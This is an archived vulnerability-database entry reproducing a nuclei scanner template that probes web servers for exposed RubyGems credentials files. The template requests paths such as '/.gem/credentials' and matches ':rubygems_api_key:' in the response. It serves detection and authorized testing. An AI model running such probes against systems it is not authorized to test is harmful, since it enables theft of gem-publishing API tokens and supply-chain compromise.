---
title: 'rubygems-credentials-exposure: Ruby Gem::ConfigFile Credential - Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ruby gems
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/rubygems-credentials-exposure.yaml
biupoc_url: https://poc.biu.life/ti/ysd74j1K6ZrIad-lAG_H4i4oO-B92rBXhfp2T_nhkz9g_w_IZ7OduAF-amq-7jT9V1ZfelcutsUtL76U74n0OJYvfU3-QuvP5PfY_CVMUr7jm0Wz
references:
- https://pentest-tools.com/vulnerabilities-exploits/ruby-gem-configfile-credential-exposure_28707
- https://s4e.io/tools/ruby-gemconfigfile-credential-exposure-detection-scanner
- https://docs.ruby-lang.org/en/master/Gem/ConfigFile.html
- https://ruby-doc.org/3.1.2/stdlibs/rubygems/Gem/ConfigFile.html
- https://github.com/rubygems/rubygems/issues/7185
---

# rubygems-credentials-exposure: Ruby Gem::ConfigFile Credential - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ysd74j1K6ZrIad-lAG_H4i4oO-B92rBXhfp2T_nhkz9g_w_IZ7OduAF-amq-7jT9V1ZfelcutsUtL76U74n0OJYvfU3-QuvP5PfY_CVMUr7jm0Wz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruby gems
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Ruby Gem credentials file is exposed, potentially leaking RubyGems API keys. The ~/.gem/credentials file stores authentication tokens for publishing gems to RubyGems.org or private gem servers.

## PoC

```yaml
id: rubygems-credentials-exposure

info:
  name: Ruby Gem::ConfigFile Credential - Exposure
  author: theamanrawat
  severity: high
  description: |
    Ruby Gem credentials file is exposed, potentially leaking RubyGems API keys. The ~/.gem/credentials file stores authentication tokens for publishing gems to RubyGems.org or private gem servers.
  reference:
    - https://guides.rubygems.org/rubygems-org-api/
    - https://blog.rubygems.org/2020/07/28/api-key-leak.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
  metadata:
    verified: false
    max-request: 3
  tags: exposure,rubygems,credentials,config,token,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.gem/credentials"
      - "{{BaseURL}}/credentials"
      - "{{BaseURL}}/.gem/credentials.yaml"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - ":rubygems_api_key:"

      - type: word
        part: body
        words:
          - "<html"
          - "<body"
          - "<!DOCTYPE"
          - "<script"
          - "<?php"
        negative: true

      - type: status
        status:
          - 200
# digest: 490a0046304402202b42b7c85840bbb6f34c885fb72ff894d2cf2417759ddd99e308573b7253dacd0220668314b820f884fd5c5cc23fbd5a5ebc7e75b2e609ee4463fa291ded488015c3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_rubygems-credentials-exposure-ruby-gem-configfile-credential-exposure.yaml`](../../pocs/2026/2026_rubygems-credentials-exposure-ruby-gem-configfile-credential-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/rubygems-credentials-exposure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/ruby-gem-configfile-credential-exposure_28707
- https://s4e.io/tools/ruby-gemconfigfile-credential-exposure-detection-scanner
- https://docs.ruby-lang.org/en/master/Gem/ConfigFile.html
- https://ruby-doc.org/3.1.2/stdlibs/rubygems/Gem/ConfigFile.html
- https://github.com/rubygems/rubygems/issues/7185
